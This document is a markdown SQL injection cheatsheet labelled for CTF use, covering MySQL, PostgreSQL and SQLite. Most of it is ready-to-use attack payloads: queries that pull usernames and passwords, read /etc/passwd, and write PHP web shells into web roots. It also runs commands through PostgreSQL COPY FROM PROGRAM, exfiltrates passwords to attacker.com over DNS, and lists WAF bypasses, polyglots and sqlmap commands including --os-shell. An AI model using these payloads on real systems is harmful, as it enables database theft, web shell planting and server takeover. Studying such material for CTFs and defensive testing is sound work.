# SQLi Master Cheatsheet — CTF Edition
> Full offensive reference · Every engine · Every bypass · Every trick

---

## TABLE OF CONTENTS
1. [Detection & Fingerprinting](#1-detection--fingerprinting)
2. [MySQL / MariaDB](#2-mysql--mariadb)
   - 2.1 Error-Based
   - 2.2 Time-Based & Boolean
   - 2.3 File Read/Write (LOAD_FILE / INTO OUTFILE)
   - 2.4 MySQL Specific Tricks
3. [PostgreSQL](#3-postgresql)
   - 3.1 Error-Based & Blind
   - 3.2 Command Execution (RCE)
   - 3.3 File Read/Write (COPY, Large Objects)
   - 3.4 PostgreSQL Specific Tricks
4. [SQLite](#4-sqlite)
   - 4.1 Basic & Error-Based
   - 4.2 SQLite RCE (ATTACH DATABASE)
   - 4.3 SQLite Specific Tricks
5. [Advanced CTF Scenarios](#5-advanced-ctf-scenarios)
   - 5.1 Second Order SQLi
   - 5.2 Truncation Attacks
   - 5.3 LIMIT / ORDER BY / GROUP BY Injection
   - 5.4 JSON/XML based SQLi
   - 5.5 Quine SQLi
   - 5.6 Out-Of-Band (OOB) SQLi
6. [WAF & Filter Bypasses — The Full Arsenal](#6-waf--filter-bypasses--the-full-arsenal)
   - 6.1 Spaces Blacklisted
   - 6.2 Quotes Blacklisted
   - 6.3 Commas Blacklisted
   - 6.4 OR / AND Blacklisted
   - 6.5 Keywords Blacklisted (SELECT/UNION)
   - 6.6 WAF Polyglots
7. [Tooling Commands](#7-tooling-commands)

---

## 1. Detection & Fingerprinting

### Universal Probes
```sql
'
"
`
\)
')
")
`
\
%bf%27
```

### Logical / Math Probes
```sql
id=1 OR 1=1
id=1 AND 1=2
id=1' OR '1'='1
id=1" OR "1"="1
id=1/1     → Returns 1
id=1/0     → Error or 0
id=1-0     → Returns 1
id=1*1     → Returns 1
```

### String Concatenation Fingerprinting
```sql
'a' 'b'           → MySQL
'a' + 'b'         → MSSQL / SQLite
'a' || 'b'        → PostgreSQL / SQLite / Oracle
CONCAT('a','b')   → MySQL / PostgreSQL / Oracle
```

### Version Fingerprinting
```sql
@@version             → MySQL / MSSQL
version()             → PostgreSQL / MySQL
sqlite_version()      → SQLite
v$version             → Oracle
```

---

## 2. MySQL / MariaDB

### 2.1 Error-Based
Extract data directly in the error message. Requires errors to be visible.

**ExtractXML (MySQL >= 5.1):**
```sql
AND extractvalue(rand(),concat(0x3a,(SELECT concat(user,0x3a,password) FROM users LIMIT 0,1)))
```

**UpdateXML (MySQL >= 5.1.5):**
```sql
AND updatexml(rand(),concat(0x3a,(SELECT concat(user,0x3a,password) FROM users LIMIT 0,1)),null)
```

**BIGINT Overflow (MySQL ~ 5.5):**
```sql
AND (SELECT 2*(IF((SELECT * FROM (SELECT (SELECT version()))s), 8446744073709551610, 8446744073709551610)))
```

**Double Query / Duplicate Key:**
```sql
AND (SELECT 1 FROM(SELECT count(*),concat((SELECT (SELECT concat(user,0x3a,password)) FROM users LIMIT 0,1),floor(rand(0)*2))x FROM information_schema.tables GROUP BY x)a)
```

### 2.2 Time-Based & Boolean

**Time-based:**
```sql
AND IF(ASCII(SUBSTRING((SELECT database()),1,1))=115, SLEEP(5), 0)
AND (SELECT * FROM (SELECT(SLEEP(5)))a)
# Heavy Query (if SLEEP is blocked):
AND (SELECT count(*) FROM information_schema.columns A, information_schema.columns B, information_schema.columns C)
```

**Binary Search for Boolean Blind (Faster than iterating 0-255):**
```sql
AND ASCII(SUBSTRING((SELECT database()),1,1)) > 100
AND ASCII(SUBSTRING((SELECT database()),1,1)) < 110
```

**Bitwise Boolean Blind (Even faster - 8 requests per char):**
```sql
AND (ASCII(SUBSTRING((SELECT database()),1,1)) & 1) = 1
AND (ASCII(SUBSTRING((SELECT database()),1,1)) & 2) = 2
AND (ASCII(SUBSTRING((SELECT database()),1,1)) & 4) = 4
```

### 2.3 File Read/Write (Requires FILE privilege)

**Read File:**
```sql
UNION SELECT 1, LOAD_FILE('/etc/passwd'), 3
UNION SELECT 1, LOAD_FILE(0x2f6574632f706173737764), 3
```

**Write File (Web Shell):**
```sql
UNION SELECT 1, '<?php system($_GET["c"]); ?>', 3 INTO OUTFILE '/var/www/html/shell.php'
UNION SELECT 1, '<?php system($_GET["c"]); ?>', 3 INTO DUMPFILE '/var/www/html/shell.php'
```

### 2.4 MySQL Specific Tricks

**Bypass `information_schema` filter:**
Use `mysql.innodb_table_stats` or `sys.schema_table_statistics`.
```sql
SELECT table_name FROM mysql.innodb_table_stats;
SELECT table_name FROM sys.schema_table_statistics;
```

**Implicit Casting:**
MySQL casts strings to integers if compared.
```sql
SELECT * FROM users WHERE id = '1a';   → Returns row with id 1
SELECT * FROM users WHERE id = '0'='0'; → Returns all (evaluates to 1)
```

---

## 3. PostgreSQL

### 3.1 Error-Based & Blind

**Cast Error:**
```sql
AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)
AND 1=CAST((SELECT current_setting('server_version')) AS numeric)
```

**Time-based:**
```sql
AND 1=(CASE WHEN (ASCII(SUBSTR((SELECT password FROM users LIMIT 1),1,1))=97) THEN (SELECT 1 FROM pg_sleep(5)) ELSE 1 END)
```

### 3.2 Command Execution (RCE)
Requires superuser (`postgres`).

**CVE-2019-9193 (COPY TO/FROM PROGRAM):**
```sql
DROP TABLE IF EXISTS cmd_exec;
CREATE TABLE cmd_exec(cmd_output text);
COPY cmd_exec FROM PROGRAM 'id';
SELECT * FROM cmd_exec;
```

### 3.3 File Read/Write (COPY, Large Objects)

**File Read via COPY:**
```sql
CREATE TABLE file_read(content text);
COPY file_read FROM '/etc/passwd';
SELECT * FROM file_read;
```

**File Write via COPY:**
```sql
COPY (SELECT '<?php system($_GET["c"]); ?>') TO '/var/www/html/shell.php';
```

**File Read via lo_import (Large Objects):**
```sql
SELECT lo_import('/etc/passwd'); -- returns OID (e.g. 1337)
SELECT lo_get(1337);
```

### 3.4 PostgreSQL Specific Tricks

**String concatenation without quotes:**
```sql
SELECT CHR(65)||CHR(66)||CHR(67); -- 'ABC'
SELECT $something$ABC$something$; -- Dollar-quoted strings bypass quote filters!
```

**Current database/user:**
```sql
SELECT current_database();
SELECT current_user;
```

---

## 4. SQLite

### 4.1 Basic & Error-Based
SQLite doesn't have many error-based vectors, mostly boolean or UNION based.

**Enum Tables:**
```sql
UNION SELECT 1, name FROM sqlite_master WHERE type='table'
UNION SELECT 1, sql FROM sqlite_master WHERE type='table' AND name='users'
```

**String building without quotes:**
```sql
CHAR(115)||CHAR(113)||CHAR(108)||CHAR(105) -- 'sqli'
```

### 4.2 SQLite RCE (ATTACH DATABASE)
If the application is PHP and PDO allows multiple queries (or if it's a direct connection), you can create a PHP shell.

```sql
ATTACH DATABASE '/var/www/html/shell.php' AS pwn;
CREATE TABLE pwn.shell (code TEXT);
INSERT INTO pwn.shell VALUES ('<?php system($_GET["cmd"]); ?>');
```

### 4.3 SQLite Specific Tricks

**Time-based (Requires random/math modules, not always present):**
```sql
AND (SELECT count(*) FROM sqlite_master T1, sqlite_master T2, sqlite_master T3, sqlite_master T4) > 0
```
OR using `LIKE` regex DOS (if vulnerable PCRE is used).

**Hex Literal Strings:**
```sql
SELECT X'616263'; -- 'abc'
```

---

## 5. Advanced CTF Scenarios

### 5.1 Second Order SQLi
Input is safely escaped (e.g., `real_escape_string`) and inserted into the DB. Later, it's retrieved and used in another query *without* escaping.
- Register as `admin'--`
- Change password -> Updates password for `admin` because the second query is `UPDATE users SET pass='X' WHERE user='admin'--'`

### 5.2 Truncation Attacks
MySQL column `username VARCHAR(20)`.
- Register: `admin               x` (15 spaces)
- Insert truncates it to `admin               ` (20 chars)
- MySQL ignores trailing spaces in comparisons, so this matches `admin`. You take over the admin account.

### 5.3 LIMIT / ORDER BY / GROUP BY Injection
When injection point is after `ORDER BY` or `LIMIT`.

**ORDER BY (Boolean Blind):**
```sql
ORDER BY (CASE WHEN (SUBSTRING(version(),1,1)='5') THEN id ELSE username END)
ORDER BY IF(SUBSTRING(version(),1,1)='5', sleep(5), 1)
```

**LIMIT (Error-Based):**
MySQL `LIMIT 0,1` doesn't allow UNION. Must use procedure analyse.
```sql
LIMIT 0,1 PROCEDURE ANALYSE(extractvalue(rand(),concat(0x3a,version())),1)
```

### 5.4 JSON / XML based SQLi
When input is JSON:
```json
{"username": "admin' OR 1=1--", "password": "123"}
```
WAFs might not parse JSON correctly. Use unicode escapes:
```json
{"username": "admin\u0027 OR 1=1--"}
```

### 5.5 Quine SQLi
A payload that outputs itself. Useful when the CTF requires the output of your query to exactly match your input (e.g., strict password checks).
```sql
REPLACE(REPLACE('SELECT REPLACE(REPLACE("$",CHAR(34),CHAR(39)),CHAR(36),"$")',CHAR(34),CHAR(39)),CHAR(36),'SELECT REPLACE(REPLACE("$",CHAR(34),CHAR(39)),CHAR(36),"$")')
```

### 5.6 Out-Of-Band (OOB) SQLi
Extracting data via DNS/HTTP requests.

**MySQL (Windows Only - Requires UNC path):**
```sql
LOAD_FILE(CONCAT('\\\\',(SELECT password FROM users),'.attacker.com\\foo'))
```

**Oracle:**
```sql
SELECT UTL_INADDR.get_host_address((SELECT password FROM users)||'.attacker.com') FROM dual;
```

---

## 6. WAF & Filter Bypasses — The Full Arsenal

### 6.1 Spaces Blacklisted
```sql
# Use comments:
SELECT/**/password/**/FROM/**/users
SELECT/*%00*/password/*%00*/FROM/*%00*/users

# Use newlines/tabs (URL Encoded):
%09, %0a, %0b, %0c, %0d, %a0

# Use parenthesis:
SELECT(password)FROM(users)WHERE(id=1)

# Use arithmetic operators:
SELECT+password+FROM+users-WHERE-id=1
```

### 6.2 Quotes Blacklisted
```sql
# Hex encoding (MySQL/SQLite):
SELECT * FROM users WHERE username = 0x61646d696e

# Char() function:
SELECT * FROM users WHERE username = CHAR(97, 100, 109, 105, 110)

# Postgres Dollar quotes:
SELECT * FROM users WHERE username = $$admin$$

# Contextual Bypass (if you control an int field before a string field):
id=123 INTO @a; SELECT @a; --
```

### 6.3 Commas Blacklisted
Common in UNION SELECT or LIMIT.

**UNION without commas (JOIN):**
```sql
UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b JOIN (SELECT 3)c
```

**LIMIT without commas:**
```sql
LIMIT 1 OFFSET 1
```

**SUBSTRING without commas:**
```sql
SUBSTRING('string' FROM 1 FOR 1)
MID('string' FROM 1 FOR 1)
```

### 6.4 OR / AND Blacklisted
```sql
OR  --> ||
AND --> &&
# Use XOR, ^, |
# Use IF() or CASE
id=1^(SELECT IF(1=1, 1, 0))
```

### 6.5 Keywords Blacklisted (SELECT/UNION)
```sql
# Case variation:
SeLeCt, UnIoN

# Inline comments (MySQL):
/*!SELECT*/ * /*!FROM*/ users

# HTTP Parameter Pollution (HPP):
id=1&id=UNION&id=SELECT... (WAF reads first, app reads all concatenated)

# Prepared Statements (MySQL Bypass SELECT filter):
SET @sql=CONCAT('SE','LECT * FROM users');
PREPARE stmt FROM @sql;
EXECUTE stmt;
```

### 6.6 WAF Polyglots
Triggers SQLi across multiple contexts.
```sql
SLEEP(1) /*' or "\ or ` or '' or "" or \\*/
1'1"1`1\1%00
```

---

## 7. Tooling Commands

```bash
# SQLMap Basics:
sqlmap -u "http://TARGET/?id=1" --dbs
sqlmap -u "http://TARGET/?id=1" --dump -T users -D app_db

# SQLMap Bypass WAF (Tamper scripts):
sqlmap -u "http://TARGET/?id=1" --tamper=space2comment,between,randomcase

# SQLMap POST request:
sqlmap -u "http://TARGET/login" --data="user=admin&pass=123"

# SQLMap Custom headers/Cookies:
sqlmap -u "http://TARGET/" --cookie="session=xyz" --level=2
sqlmap -u "http://TARGET/" --headers="X-Forwarded-For: *" --level=3

# SQLMap OS Shell:
sqlmap -u "http://TARGET/?id=1" --os-shell

# Ghauri (Modern alternative to SQLMap):
ghauri -u "http://TARGET/?id=1" --dbs
```

---
*Built for high-level CTF use. All payloads are for authorized security testing only.*
